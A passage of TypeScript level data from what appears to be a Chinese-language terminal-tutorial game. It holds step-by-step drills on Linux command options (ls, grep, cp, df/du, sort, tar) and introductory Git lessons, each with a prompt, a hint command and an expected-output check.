    { id: "verify-removed", title: "第五步：删空之后 -l 会说什么", prompt: "再看一眼 —— 现在它连注释都没有了。", check: "no crontab for student —— 这句和「计划表是空的」不一样：文件已经不存在了，等于这个人从来没有过计划表", hint: "crontab -l", command: "crontab -l", action: "crontab-list", outcome: { kind: "output" as const, contains: "no crontab for student" } },
  ]},

  // ── Phase 12: 短参数专项第二辑 (61-66) ──
  // 43-46 练的是「工具本身的用法」，这六关练的是「同一个字母在不同命令里的分工」：
  // ls -d、grep 的六个字母、cp 的 -r/-p、df 与 du 的层级差、sort 的 -n/-r/-u/-k、tar 的 -t/-x/-C。
  { id: 61, title: "ls -d 与隐藏文件", subtitle: "🧭 ls 的两个小开关能省掉一堆麻烦：-a 把点开头的文件和 . / .. 都亮出来，-d 让它只报目录自己那一行、别钻进去。合起来 ls -ld 就是「看一个目录本身的权限」的标准姿势 —— 有些目录你进不去，但完全看得出它为什么进不去。", difficulty: 2, icon: "🧭", steps: [
    { id: "ls-all", title: "第一步：把藏起来的都亮出来", prompt: "看自己的家目录：默认的 ls 只给你一半的真相。加上 -a 再看一遍。", check: "多出一堆点开头的（.bashrc、.profile、.gitconfig…），还多了两个特别的条目 ./ 和 ../ —— 每个目录里都有这两个，一个指自己、一个指上级", hint: "ls -a ~", command: "ls -a ~", action: "ls", outcome: { kind: "output" as const, contains: ["./", "../", ".bashrc", ".gitconfig", ".profile"] } },
    { id: "ls-dir-only", title: "第二步：只看目录自己那一行", prompt: "root 的家目录你进不去。但「它是什么权限」这件事你还是有权知道 —— 用 -d 让它别钻进去，只报这一行。", check: "drwx------ root root —— 只有属主能读能写能进，别人一概进不来。注意：这里没有报错，因为 -d 根本不需要进去", hint: "ls -ld /root", command: "ls -ld /root", action: "ls-long", outcome: { kind: "output" as const, contains: ["drwx------", "root"] } },
    { id: "ls-denied", title: "第三步：同一个路径，不带 -d 就撞墙", prompt: "现在去掉 -d 再看同一个目录：它想干什么？", check: "Permission denied —— 不带 -d 时 ls 要「进去列内容」，就被权限位挡住了。第一步和第二步的差别就是这一关的核心：看目录本身 vs 看目录里面", hint: "ls /root", command: "ls /root", action: "ls", expectError: true, outcome: { kind: "output" as const, contains: "Permission denied" } },
    { id: "ls-inside", title: "第四步：换一个有权限的目录看里面", prompt: "nginx 的日志目录你能进去。先不带 -d，列出里面的东西。", check: "两个文件：access.log 和 error.log —— 这才是「目录里的内容」", hint: "ls -l /var/log/nginx", command: "ls -l /var/log/nginx", action: "ls-long", outcome: { kind: "output" as const, contains: ["access.log", "error.log"] } },
    { id: "ls-dir-perm", title: "第五步：同一个目录，只看它自己", prompt: "同一个路径，这次加上 -d。对比一下输出 —— 上一屏那一堆文件全没了，只剩一行。", check: "只有一行：drwxr-xr-x root root nginx。r-x 是所有用户都能进能列、但不能写 —— 目录的 r 是「能列名单」、x 是「能进去」，两个都要有才列得出来", hint: "ls -ld /var/log/nginx", command: "ls -ld /var/log/nginx", action: "ls-long", outcome: { kind: "output" as const, contains: ["drwxr-xr-x", "nginx"], notContains: "access.log" } },
    { id: "ls-lah", title: "第六步：三个开关叠在一起", prompt: "最后把「显示隐藏项」和「人读的大小」一起打开，看日志目录的全貌。", check: "./ 和 ../ 都在（这样你一眼就知道当前是在哪个目录下看的），大小是人眼能读的 4.0K 这种写法 —— 巡检机器时这一条基本就是默认视角", hint: "ls -lah /var/log", command: "ls -lah /var/log", action: "ls-long", outcome: { kind: "output" as const, contains: ["./", "../", "auth.log", "syslog"] } },
  ]},
  { id: 62, title: "grep 的六个字母", subtitle: "🔎 grep 的字母表里有六个天天要用的：-i 忽略大小写、-n 带行号、-v 反选、-c 只数个数、-l 只报文件名、-r 递归整个目录。它们回答的是六个不同的问题 ——「有没有」「在哪一行」「除了它还有什么」「一共几条」「哪几个文件」「跨文件都在哪」。", difficulty: 3, icon: "🔎", steps: [
    { id: "grep-i", title: "第一步：-i 忽略大小写", prompt: "~/lab/app/access.log 里搜 error。日志里两种写法都有（小写 error 和大写 ERROR），你要一次都抓出来。", check: "命中两行：一行带小写的 error（500 那条），一行带大写的 ERROR（200 但超时那条）—— 不加 -i 只能抓到其中一条", hint: "grep -i error ~/lab/app/access.log", command: "grep -i error ~/lab/app/access.log", action: "grep", outcome: { kind: "output" as const, contains: ["error while reading upstream", "ERROR upstream timeout"], lines: 2 } },
    { id: "grep-n", title: "第二步：-n 告诉我它在第几行", prompt: "抓到内容还不够，要改的时候得跳到那一行去。让 grep 把行号也带上。", check: "输出开头是 4: —— 第 4 行。真机上拿到行号就能 vim +4 文件 直接跳过去，这一对组合拳每天都在用", hint: "grep -n error ~/lab/app/access.log", command: "grep -n error ~/lab/app/access.log", action: "grep", outcome: { kind: "output" as const, contains: "4:", lines: 1 } },
    { id: "grep-v", title: "第三步：-v 反选（把剩下的给我）", prompt: "反过来想：除了响应 200 的那些，日志里还有什么？把 200 剔掉，剩下的就是你要看的。", check: "剩下三行：201（创建成功）、404（找不到页面）、500（后端报错）。注意有一行也被剔掉了 —— 那行虽然报错，但它的响应字节数里恰好也有 200 这三个数字，所以 -v 是「整行不含这个字」，比你想的更粗暴", hint: "grep -v 200 ~/lab/app/access.log", command: "grep -v 200 ~/lab/app/access.log", action: "grep-v", outcome: { kind: "output" as const, contains: ["201 88", "404 153", "500 210"], lines: 3 } },
    { id: "grep-c", title: "第四步：-c 只要一个数字", prompt: "报告里要写「今天成功几次」。别把整行都打出来，只要个数。", check: "输出就一行、只有 2 —— 含 200 的行有两行。写在报告里的数字就靠它，不用自己数", hint: "grep -c 200 ~/lab/app/access.log", command: "grep -c 200 ~/lab/app/access.log", action: "grep", outcome: { kind: "output" as const, contains: "2", exact: true, lines: 1 } },
    { id: "grep-l", title: "第五步：-l 只报文件名", prompt: "这个目录里有两个 .log。别打印任何日志内容，只告诉我「哪几个文件里有 upstream 这个字」。", check: "两行、都是文件路径 —— 一行日志内容都没有。日志有几百兆的时候，-l 是你唯一敢用的那个开关", hint: "grep -l upstream ~/lab/app/*.log", command: "grep -l upstream ~/lab/app/*.log", action: "grep-list", outcome: { kind: "output" as const, contains: ["access.log", "error.log"], lines: 2 } },
    { id: "grep-r", title: "第六步：-r 递归整个目录", prompt: "最后一问：不指定文件，让 grep 自己把整个 ~/lab/app 目录翻一遍 —— 哪个文件里都有 upstream，命中在哪一行。", check: "每行前面多了文件名: 前缀 —— 因为答案来自多个文件，它必须告诉你这条是哪来的。目录里还没别的文件，以后多了也不用手工拼文件名列表", hint: "grep -r upstream ~/lab/app", command: "grep -r upstream ~/lab/app", action: "grep", outcome: { kind: "output" as const, contains: ["access.log:", "error.log:", "[warn]"] } },
  ]},
  { id: 63, title: "cp 的三副面孔", subtitle: "📋 复制一个文件谁都行，复制一个目录就有讲究了：cp 不加 -r 会直接拒绝你（这是保护，不是坏）。再看「复制出来的文件归谁」—— 不带 -p 的 cp 造出来的是「你的」文件，带 -p 的才把原属主和权限一起搬过来。生产上复制配置，差的就是这一点。", difficulty: 3, icon: "📋", steps: [
    { id: "cp-plain", title: "第一步：最普通的复制", prompt: "把 nginx 的访问日志复制一份到 /tmp。注意真机复制成功时的表现。", check: "命令静默、一个字都不打 —— Unix 的规矩：成功就是不说话。所以复制完必须自己 ls 一下确认真出来了", hint: "cp /var/log/nginx/access.log /tmp/access.log", command: "cp /var/log/nginx/access.log /tmp/access.log", action: "cp", outcome: { kind: "file" as const, path: "/tmp/access.log" } },
    { id: "cp-v", title: "第二步：-v 让它念出来", prompt: "再复制一份，这次要它把「从哪个文件到什么文件」念给你听。", check: "多出一行 '/var/log/nginx/access.log' -> '/tmp/access2.log' —— 在 cp 后面 -v 是 verbose（说细节），跟 rm -f 的 f 一样，同一个字母在不同命令里管的完全不是一件事", hint: "cp -v /var/log/nginx/access.log /tmp/access2.log", command: "cp -v /var/log/nginx/access.log /tmp/access2.log", action: "cp", outcome: { kind: "all" as const, of: [{ kind: "file" as const, path: "/tmp/access2.log" }, { kind: "output" as const, contains: "'/var/log/nginx/access.log' -> '/tmp/access2.log'" }] } },
    { id: "cp-dir-denied", title: "第三步：直接复制目录会怎样", prompt: "现在想复制整个 nginx 日志目录。先按最直觉的写法试一次（不带任何开关），看清楚它的答复。", check: "cp: -r not specified; omitting directory —— 它拒绝复制目录，但措辞很讲究：omitting 是「跳过」，不是「失败得不明不白」。这是怕你手一抖把整棵目录树复制成双份", hint: "cp /var/log/nginx /tmp/nginx-copy", command: "cp /var/log/nginx /tmp/nginx-copy", action: "cp", expectError: true, outcome: { kind: "output" as const, contains: "-r not specified; omitting directory" } },
    { id: "cp-r", title: "第四步：-r 递归复制整个目录", prompt: "确认了它要的是 -r，那就带上它再来一次。", check: "命令静默；/tmp/nginx-copy 成了目录 —— 在 cp 后面 -r 是 recursive（连同下面的所有内容一起复制）", hint: "cp -r /var/log/nginx /tmp/nginx-copy", command: "cp -r /var/log/nginx /tmp/nginx-copy", action: "cp", outcome: { kind: "dir" as const, path: "/tmp/nginx-copy" } },
    { id: "cp-owner", title: "第五步：复制出来的文件归谁", prompt: "看一眼复制出来的那两个文件 —— 特别看属主那一列，和原文件比一比。", check: "access.log 和 error.log 都在，但属主是 student（原文件是 root 的）—— 不带 -p 的 cp 造出来的是「你」的文件：属主、权限、时间戳全按你的默认来", hint: "ls -l /tmp/nginx-copy", command: "ls -l /tmp/nginx-copy", action: "ls-long", outcome: { kind: "output" as const, contains: ["access.log", "error.log", "student"] } },
    { id: "cp-preserve", title: "第六步：-p 连属主一起搬过来", prompt: "有些场景必须原样搬（比如复制一份别人的证书、或者做备份留档）。这次带上保留开关，从 root 身份复制一份。", check: "新文件的属主还是 root —— 在 cp 后面 -p 是 preserve（属主、权限、时间戳一起保留）。备份文件、复制证书、迁移配置都靠它", hint: "sudo cp -p /var/log/nginx/access.log /tmp/keep.log", command: "sudo cp -p /var/log/nginx/access.log /tmp/keep.log", action: "cp", outcome: { kind: "owner" as const, path: "/tmp/keep.log", user: "root" } },
  ]},
  { id: 64, title: "df 与 du：盘级和目录级", subtitle: "📈 df 和 du 回答的是两个层级的问题：df 看文件系统（这块盘一共多大、用了多少），du 看目录（这个目录里装了多少）。它们经常对不上，而且「对不上」本身就是线索 —— 一个是盘级真相，一个是你看得见的那些文件的合计。", difficulty: 3, icon: "📈", steps: [
    { id: "df", title: "第一步：先看盘级的账", prompt: "巡检第一步永远是看盘：哪块盘快满了。人的写法（-h）让数字带单位。", check: "/dev/sdb1 挂的 /data 已经用到 90% —— 这一行是「这块盘」的账，不管你往里放了什么，它统统算", hint: "df -h", command: "df -h", action: "df", outcome: { kind: "output" as const, contains: ["/dev/sdb1", "90%", "/data"] } },
    { id: "du-total", title: "第二步：再看这个目录装了多少", prompt: "盘级数字看完了，现在想知道 /data 这个目录本身占了多少。du -s 只给合计、-h 给人读的单位。", check: "3.8G /data —— 注意它比盘级那个 85G 小得多。du 是「把这些目录里的文件加起来」，它只算你看得见的东西", hint: "du -sh /data", command: "du -sh /data", action: "du", outcome: { kind: "output" as const, contains: ["3.8G", "/data"] } },
    { id: "du-depth", title: "第三步：是哪几个文件吃掉的", prompt: "只知道总数没法处理。让它把 /data 下面第一层的东西各占多少都报出来。", check: "database.db 2.1G、big.log 1.8G，两个大文件加上两个空目录就是那 3.8G —— --max-depth=1 是「只看第一层」，定位大文件全靠它", hint: "du -h --max-depth=1 /data", command: "du -h --max-depth=1 /data", action: "du", outcome: { kind: "output" as const, contains: ["2.1G", "1.8G", "database.db", "big.log"] } },
    { id: "du-logs", title: "第四步：顺手看一眼日志目录", prompt: "同样的问法问另一个目录：日志一共占了多少。", check: "1.2G /var/log —— 日志是第二常见的「盘莫名变满」元凶，所以巡检脚本里这两个目录基本都会各查一次", hint: "du -sh /var/log", command: "du -sh /var/log", action: "du", outcome: { kind: "output" as const, contains: ["1.2G", "/var/log"] } },
    { id: "df-one", title: "第五步：把两个数字摆在一起看", prompt: "现在单独看 /data 这块盘的盘级账，和第二步算出来的目录合计放一起比。", check: "盘级写着用了 85G，而 du 加起来只有 3.8G —— 差出来那 80 多个 G 不是没算对：那块盘上还有别的目录、还有别的用户的东西、还有「已经被删掉但进程还开着的文件」（du 看不见、df 照算）。所以盘满的排查永远要两边看", hint: "df -h /data", command: "df -h /data", action: "df", outcome: { kind: "output" as const, contains: ["100G", "85G", "/data"] } },
  ]},
  { id: 65, title: "sort 的四个字母", subtitle: "🔤 sort 默认按「字符串」排 —— 所以 100 会排在 19 前面（先比第一个字符）。-n 才是按数值、-r 反过来、-u 顺手去重、-k2 指定按第几列排。四个字母一次过完：日志里排 IP、排大小、排主机名全靠它们。", difficulty: 3, icon: "🔤", steps: [
    { id: "sort-default", title: "第一步：默认排序（先看它有多不靠谱）", prompt: "~/lab/numbers.txt 是一堆乱七八糟的数字。先按最普通的方式排一遍，仔细看开头的几个数。", check: "100 和 1000 排在了 19 和 3 的前面 —— 因为默认是按字符逐个比：'1' 比 '4' 小，所以 100 就跑到前面去了。这就是「排序结果看着不对」的头号原因", hint: "sort ~/lab/numbers.txt", command: "sort ~/lab/numbers.txt", action: "sort", outcome: { kind: "output" as const, contains: ["100", "1000", "19", "3"] } },
    { id: "sort-n", title: "第二步：-n 按数值排", prompt: "数字就该按大小排。加上那个让 sort 认识「这是一整个数」的开关。", check: "最小的 3 跑到最前面、1000 在最后 —— 在 sort 后面 -n 是 numeric（按数值比较），处理数字永远要带上它", hint: "sort -n ~/lab/numbers.txt", command: "sort -n ~/lab/numbers.txt", action: "sort", outcome: { kind: "output" as const, contains: ["3", "7", "19", "21", "42", "58", "100", "1000"], lines: 10 } },
    { id: "sort-nr", title: "第三步：-r 倒过来", prompt: "要「从大到小」（比如找出最大的几个），再加一个字母。", check: "1000 在最上面、3 在最后 —— 在 sort 后面 -r 是 reverse（倒序），和 -n 叠着写就是「按数值从大到小」", hint: "sort -nr ~/lab/numbers.txt", command: "sort -nr ~/lab/numbers.txt", action: "sort", outcome: { kind: "output" as const, contains: ["1000", "100", "58", "3"], lines: 10 } },
    { id: "sort-u", title: "第四步：-u 顺手去重", prompt: "~/lab/dupes.txt 里有重复的服务名。把重复的合并掉，每个只留一份。", check: "只剩三行：order-service、payment-service、user-service —— -u 是 unique（去重）。顺序很重要：它是「排完序后把相邻的重复项去掉」，所以 sort -u 才是标准写法，单用 uniq 只能去掉挨着的重复行", hint: "sort -u ~/lab/dupes.txt", command: "sort -u ~/lab/dupes.txt", action: "sort", outcome: { kind: "output" as const, contains: ["order-service", "payment-service", "user-service"], lines: 3 } },
    { id: "sort-k2", title: "第五步：-k2 按第二列排", prompt: "~/lab/hosts.txt 是一张两列的机器表：IP 和主机名。现在要按主机名排序 —— 也就是「按第 2 列排」。", check: "第一行是 db-01（它排在最前），后面依次是 web-01、web-02、web-03 —— 在 sort 后面 -k2 是 key 2（按第 2 列比较）。IP 排不顺、按机器名一排就整齐了", hint: "sort -k2 ~/lab/hosts.txt", command: "sort -k2 ~/lab/hosts.txt", action: "sort", outcome: { kind: "output" as const, contains: ["db-01", "web-01", "web-02", "web-03"], lines: 4 } },
  ]},
  { id: 66, title: "tar 验货与按字节看文件", subtitle: "🗜 交包之前要验货，验货要会三个动作：看包里有什么、解到别处去、别把当前目录铺满。顺便补上 head -c 和 wc -c 这两个「按字节看文件」的用法 —— 大文件不敢 cat 的时候，它们是你的第一只手电筒。", difficulty: 3, icon: "🗜", steps: [
    { id: "cd-home", title: "第一步：走进要打包的目录", prompt: "这一关打包的是 ~/lab 里的东西。先走进那个目录，后面全用相对路径 —— 这样打出来的包才干净。", check: "提示符前面变成 ~/lab —— 进了 ~/lab 之后，里面的文件直接写文件名就行，不用再写一长串路径", hint: "cd ~/lab", command: "cd ~/lab", action: "cd", outcome: { kind: "cwd" as const, path: "~/lab" } },
    { id: "wc-bytes", title: "第二步：这个文件到底多大", prompt: "先量一下手边的 notes.md。按字节数。", check: "236 notes.md —— wc 的 -c 是 bytes（字节数）。要行数用 -l，要字数用 -w，三个字母各管一样", hint: "wc -c notes.md", command: "wc -c notes.md", action: "wc", outcome: { kind: "output" as const, contains: "236 notes.md" } },
    { id: "head-bytes", title: "第三步：按字节看开头", prompt: "head 默认给前 10 行。这次改成「给我前 60 个字节」—— 大文件、二进制文件都靠它先看一眼。", check: "前 60 个字节打出来（到 flag dri 那里断掉）—— head 后面 -n 是按行、-c 是按字节，别混", hint: "head -c 60 notes.md", command: "head -c 60 notes.md", action: "head", outcome: { kind: "output" as const, contains: ["# lab notes", "this directory is a scratch pad"] } },
    { id: "tar-create", title: "第四步：打包", prompt: "把 notes.md 打成一个压缩包，包放在家目录叫 lab-notes.tar.gz。注意：包名里写 .gz 不产生压缩，要靠字母开关。", check: "命令静默；家目录里多出 lab-notes.tar.gz —— -c 是 create、-z 是 gzip 压缩、-f 后面跟包名，三个字母一次写全", hint: "tar -czf ~/lab-notes.tar.gz notes.md", command: "tar -czf ~/lab-notes.tar.gz notes.md", action: "tar-create", outcome: { kind: "file" as const, path: "~/lab-notes.tar.gz" } },
    { id: "tar-list", title: "第五步：-t 先看包里有什么", prompt: "交包之前先验货：把包里的成员列出来。注意只列名字、不解开。", check: "只有一行 notes.md —— 你打包时给的是相对路径，所以包里存的也是相对路径，解出来就在当前目录下（给绝对路径的话真机 tar 会把开头的斜杠去掉，这里也照这个规矩理解）", hint: "tar -tf ~/lab-notes.tar.gz", command: "tar -tf ~/lab-notes.tar.gz", action: "tar-list", outcome: { kind: "output" as const, contains: "notes.md", lines: 1 } },
    { id: "mkdir-unpack", title: "第六步：给解包找个落点", prompt: "解包千万不要在当前目录就地开箱 —— 包里几十个文件会当场铺满你的家目录。先建一个临时目录。", check: "命令静默；ls -d /tmp/unpack 能确认它建好了", hint: "mkdir /tmp/unpack", command: "mkdir /tmp/unpack", action: "mkdir", outcome: { kind: "dir" as const, path: "/tmp/unpack" } },
    { id: "tar-extract", title: "第七步：-x 解包 + -C 换目录", prompt: "把刚才那个包解到 /tmp/unpack 去。解包用 -x，换目录用 -C（大写 C，后面跟目标目录）。", check: "解出来的文件在 /tmp/unpack/notes.md，而 ~/lab 里一个文件都没多（ls 一下就知道）—— -C 就是干这个的：在你指定的地方拆包", hint: "tar -xzf ~/lab-notes.tar.gz -C /tmp/unpack", command: "tar -xzf ~/lab-notes.tar.gz -C /tmp/unpack", action: "tar-extract", outcome: { kind: "file" as const, path: "/tmp/unpack/notes.md" } },
  ]},
];

// ─── Challenge Levels: Git (30) ──────────────────────────────

const gitLevels: ChallengeLevel[] = [
  // ── Phase 1: 基础 (1-6) ──
  { id: 1, title: "第一次提交", subtitle: "看懂 Git 的三块区域，完成第一个版本。", difficulty: 1, icon: "⑂", steps: [
    { id: "init", title: "初始化仓库", prompt: "把当前目录变成 Git 仓库，让 Git 开始跟踪这个项目。", check: "终端提示 Initialized empty Git repository，目录里多了隐藏的 .git", hint: "git init", command: "git init", action: "git-init" },
    { id: "status", title: "查看状态", prompt: "看 Git 眼里现在是什么局面：哪些文件它还不认识。", check: "On branch main 下面有 No commits yet 和 Untracked files，列出 README.md、app.js 等 5 个文件", hint: "git status", command: "git status", action: "git-status" },
    { id: "add", title: "放入暂存区", prompt: "把这批文件放进暂存区：告诉 Git 下一次提交要包含它们。", check: "再执行 git status，这些文件变成 Changes to be committed", hint: "git add .", command: "git add .", action: "git-add" },
    { id: "commit", title: "保存版本", prompt: "把暂存区的内容存成一个版本，提交信息写「init project」。", check: "终端打印 [main 7b82368] init project，仓库里出现第一条提交", hint: 'git commit -m "init project"', command: 'git commit -m "init project"', action: "git-commit" },
  ]},
  { id: 2, title: "读懂变更", subtitle: "修改文件，查看 diff，再把变化提交。", difficulty: 2, icon: "∆", steps: [
    { id: "edit", title: "模拟修改文件", prompt: "改动 app.js，制造一处新变更（这是教学模拟的编辑命令）。", check: "终端提示 app.js modified in the working tree", hint: "git edit app.js", command: "git edit app.js", action: "git-edit" },
    { id: "diff", title: "查看差异", prompt: "对比工作区和最近一次提交，看清到底改了哪一行。", check: "diff 输出里 - 开头是旧内容、+ 开头是新内容", hint: "git diff", command: "git diff", action: "git-diff" },
    { id: "stage", title: "暂存修改", prompt: "确认改动没问题，把它放进暂存区准备提交。", check: "git status 里 app.js 显示为已暂存（modified）", hint: "git add .", command: "git add .", action: "git-add" },
    { id: "commit", title: "提交变更", prompt: "把这次修改存成一个新版本，提交信息写「update app」。", check: "终端打印 [main xxxxxxx] update app", hint: 'git commit -m "update app"', command: 'git commit -m "update app"', action: "git-commit" },
  ]},
  { id: 3, title: "分支实验室", subtitle: "创建功能分支，在不影响 main 的地方开发。", difficulty: 3, icon: "⑃", steps: [
    { id: "branch-list", title: "查看现有分支", prompt: "先看现在有哪些分支，确认自己站在 main 上。", check: "列表里只有 * main，星号就是当前分支", hint: "git branch", command: "git branch", action: "git-branch-list" },
    { id: "branch-create", title: "创建功能分支", prompt: "创建一个 feature-login 分支，把登录功能的开发隔离出去。", check: "git branch 里多出 feature-login，当前分支仍然是 main", hint: "git branch feature-login", command: "git branch feature-login", action: "git-branch" },
    { id: "switch", title: "切换分支", prompt: "切换到 feature-login，接下来在这里干活，不会影响 main。", check: "终端提示 Switched to branch 'feature-login'，星号移到新分支", hint: "git switch feature-login", command: "git switch feature-login", action: "git-switch" },
    { id: "branch-commit", title: "在分支上提交", prompt: "在这个分支上做一次完整提交：改 app.js、暂存、提交，信息写「login feature」。", check: "终端打印 [feature-login xxxxxxx] login feature", hint: 'git edit app.js → git add . → git commit -m "login feature"', command: 'git commit -m "login feature"', action: "git-commit" },
  ]},
  { id: 4, title: "合并主线", subtitle: "把完成的功能分支安全合并回 main。", difficulty: 4, icon: "⑂", steps: [
    { id: "seed-branch", title: "先造出要合并的东西", prompt: "这个仓库还是空的：先初始化、在 main 上提交一次，再新建 feature-login 并切过去提交一次。", check: "git branch 里能看到 feature-login", hint: "git init → git add . → git commit -m \"initial commit\" → git branch feature-login → git switch feature-login → git edit app.js → git add . → git commit -m \"login feature\"", command: "git commit", action: "git-commit" },
    { id: "main", title: "回到主分支", prompt: "切回 main 主分支，准备接收功能分支的成果。", check: "终端提示 Switched to branch 'main'", hint: "git switch main", command: "git switch main", action: "git-switch-main" },
    { id: "merge", title: "合并功能", prompt: "把 feature-login 合并进 main，让功能正式进入主线。", check: "终端提示 Merge made by the 'ort' strategy", hint: "git merge feature-login", command: "git merge feature-login", action: "git-merge" },
    { id: "log", title: "检查提交链", prompt: "看合并后的提交历史，确认功能提交已经进主线。", check: "git log 里出现 Merge branch 'feature-login'", hint: "git log --oneline", command: "git log --oneline", action: "git-log" },
    { id: "delete", title: "删除已合并分支", prompt: "分支已经合并，把它删掉保持列表清爽（-d 会先检查是否已合并）。", check: "终端提示 Deleted branch feature-login，分支列表里不再有它", hint: "git branch -d feature-login", command: "git branch -d feature-login", action: "git-branch-delete" },
  ]},
  { id: 5, title: "远程协作", subtitle: "连接远程仓库，将本地成果推送并拉取。", difficulty: 4, icon: "↗", steps: [
    { id: "remote", title: "添加远程地址", prompt: "远程仓库地址是 https://example.com/demo.git。用 git remote add 把它关联到本地仓库，起名 origin。", check: "命令没有输出；git remote -v 能列出 origin 的地址", hint: "git remote add origin https://example.com/demo.git", command: "git remote add origin https://example.com/demo.git", action: "git-remote" },
    { id: "remote-v", title: "验证远程配置", prompt: "确认远程地址配对了（fetch 和 push 各一行）。", check: "输出两行 origin 地址，一行 fetch、一行 push", hint: "git remote -v", command: "git remote -v", action: "git-remote-v" },
    { id: "push", title: "推送主分支", prompt: "把 main 分支推到远程，团队其他人才能看到你的提交。", check: "终端提示 main -> main，推送成功", hint: "git push -u origin main", command: "git push -u origin main", action: "git-push" },
    { id: "pull", title: "同步团队更新", prompt: "拉取远程最新改动，让本地保持最新。", check: "终端提示 Already up to date.", hint: "git pull", command: "git pull", action: "git-pull" },
  ]},
  { id: 6, title: "暂存区深入", subtitle: "精确控制哪些文件进入下一次提交。", difficulty: 3, icon: "▤", steps: [
    { id: "add-file", title: "暂存单个文件", prompt: "只把 app.js 放进暂存区，其它文件先不动 —— 精确控制这次提交的范围。", check: "git status 里只有 app.js 进入暂存区", hint: "git add app.js", command: "git add app.js", action: "git-add" },
    { id: "reset", title: "取消暂存", prompt: "反悔了：把 app.js 从暂存区退回工作区，改动本身不会丢。", check: "git status 里 app.js 从暂存区回到 Untracked files 里", hint: "git reset HEAD app.js", command: "git reset HEAD app.js", action: "git-reset" },
    { id: "status-check", title: "确认状态", prompt: "确认一下现在的状态：暂存区应该已经空了。", check: "输出里 app.js 显示为未暂存或未追踪", hint: "git status", command: "git status", action: "git-status" },
  ]},

  // ── Phase 2: 进阶 (7-14) ──
  { id: 7, title: "提交历史考古", subtitle: "用 log 和 show 深入了解每次提交的细节。", difficulty: 3, icon: "📜", steps: [
    { id: "seed-history", title: "先攒出可供考古的历史", prompt: "历史不能凭空查：先初始化仓库、在 main 上做两次\"改文件 + 提交\"。", check: "git log 能列出两条提交", hint: "git init → git add . → git commit -m \"initial commit\" → git edit app.js → git add . → git commit -m \"second change\"", command: "git commit", action: "git-commit" },
    { id: "log-graph", title: "查看图形化日志", prompt: "用图形模式看提交历史，看清分支在哪里分叉、又在哪里合并。", check: "输出每行以 * 开头，能看到分叉和合并的连线", hint: "git log --oneline --graph", command: "git log --oneline --graph", action: "git-log" },
    { id: "show", title: "查看某次提交详情", prompt: "挑最近一次提交看细节：改了什么、谁改的、什么时候改的。", check: "显示 commit 哈希、Author、Date 和 diff 内容", hint: "git show HEAD", command: "git show HEAD", action: "git-show" },
    { id: "log-author", title: "按作者筛选", prompt: "只筛出 student 的提交 —— 接手项目时先看前人干了什么。", check: "列出的每条提交作者都是 student", hint: "git log --author=student", command: "git log --author=student", action: "git-log" },
  ]},
  { id: 8, title: "撤销与回退", subtitle: "做错了不怕，Git 有后悔药。", difficulty: 5, icon: "↩", steps: [
    { id: "checkout", title: "放弃工作区修改", prompt: "放弃 app.js 里还没提交的修改，把它恢复到上次提交的样子。", check: "再执行 git diff 已经没有输出，改动被丢弃", hint: "git checkout -- app.js", command: "git checkout -- app.js", action: "git-checkout" },
    { id: "revert", title: "撤销某次提交", prompt: "安全地撤销最近一次提交：Git 会生成一个反向提交，历史完整保留。", check: "终端打印一条 Revert previous commit 提交", hint: "git revert HEAD", command: "git revert HEAD", action: "git-revert" },
    { id: "reset-soft", title: "软重置", prompt: "软重置：把 HEAD 退回上一个提交，但改动仍然留在工作区。", check: "命令没有输出，git log 少一条提交、改动却还在", hint: "git reset --soft HEAD~1", command: "git reset --soft HEAD~1", action: "git-reset" },
  ]},
  { id: 9, title: "储藏工作", subtitle: "临时切走时保存未完成的工作。", difficulty: 4, icon: "📦", steps: [
    { id: "stash", title: "储藏当前修改", prompt: "临时切走去处理别的事：把没做完的修改收进储藏区。", check: "终端提示 Saved working directory and index state WIP on main", hint: "git stash", command: "git stash", action: "git-stash" },
    { id: "stash-list", title: "查看储藏列表", prompt: "看储藏区里都存着什么。", check: "列出 stash@{0} 以及它的来源分支", hint: "git stash list", command: "git stash list", action: "git-stash-list" },
    { id: "stash-pop", title: "恢复储藏", prompt: "回到手头的工作：把最近的储藏取出来继续做。", check: "终端显示 modified: app.js，改动回到工作区", hint: "git stash pop", command: "git stash pop", action: "git-stash-pop" },
  ]},
  { id: 10, title: "标签管理", subtitle: "给重要的版本打上标记。", difficulty: 3, icon: "🏷", steps: [
    { id: "seed-history", title: "先有提交，才打得成标签", prompt: "标签是贴在提交上的，先初始化仓库并提交一次。", check: "git log 能列出提交，git tag 才是有效操作", hint: "git init → git add . → git commit -m \"initial commit\"", command: "git commit", action: "git-commit" },
    { id: "tag", title: "创建标签", prompt: "给当前提交打上 v1.0 标签 —— 发布版本要有个好记的名字。", check: "命令没有输出；git tag 能列出 v1.0", hint: "git tag v1.0", command: "git tag v1.0", action: "git-tag" },
    { id: "tag-list", title: "查看标签", prompt: "看这个仓库发布过哪些版本。", check: "列出所有标签，如 v1.0", hint: "git tag", command: "git tag", action: "git-tag-list" },
    { id: "tag-annotated", title: "创建带注释的标签", prompt: "创建一个带说明的标签 v1.1，把这次发布的原因记下来。", check: "git tag 里多出 v1.1，git show v1.1 能看到说明文字", hint: 'git tag -a v1.1 -m "fix login bug"', command: 'git tag -a v1.1 -m "fix login bug"', action: "git-tag" },
  ]},
  { id: 11, title: "变基 rebase", subtitle: "更整洁的整合方式：rebase vs merge。", difficulty: 5, icon: "⑂", steps: [
    { id: "fetch", title: "获取远程最新", prompt: "先把远程最新提交取下来但不合并，看看别人改了什么。", check: "终端显示 branch main -> FETCH_HEAD", hint: "git fetch origin", command: "git fetch origin", action: "git-fetch" },
    { id: "rebase", title: "变基到远程", prompt: "上一步 fetch 下来的远程最新提交在 origin/main。用 rebase 把本地提交搬到它之上，让历史保持一条直线。", check: "终端提示 Successfully rebased and updated refs/heads/main", hint: "git rebase origin/main", command: "git rebase origin/main", action: "git-rebase" },
    { id: "push-force", title: "推送变基结果", prompt: "把变基后的历史推上去；--force-with-lease 会先确认远程没被人抢先提交，比 --force 安全。", check: "终端提示 main -> main", hint: "git push --force-with-lease", command: "git push --force-with-lease", action: "git-push" },
  ]},
  { id: 12, title: "多分支工作流", subtitle: "同时维护 main、develop、feature 多个分支。", difficulty: 4, icon: "🌿", steps: [
    { id: "branch-dev", title: "创建 develop 分支", prompt: "创建 develop 分支，作为日常集成的开发主线。", check: "git branch 里多出 develop", hint: "git branch develop", command: "git branch develop", action: "git-branch" },
    { id: "switch-dev", title: "切换到 develop", prompt: "切到 develop，之后的日常提交都落在这里。", check: "终端提示 Switched to branch 'develop'", hint: "git switch develop", command: "git switch develop", action: "git-switch" },
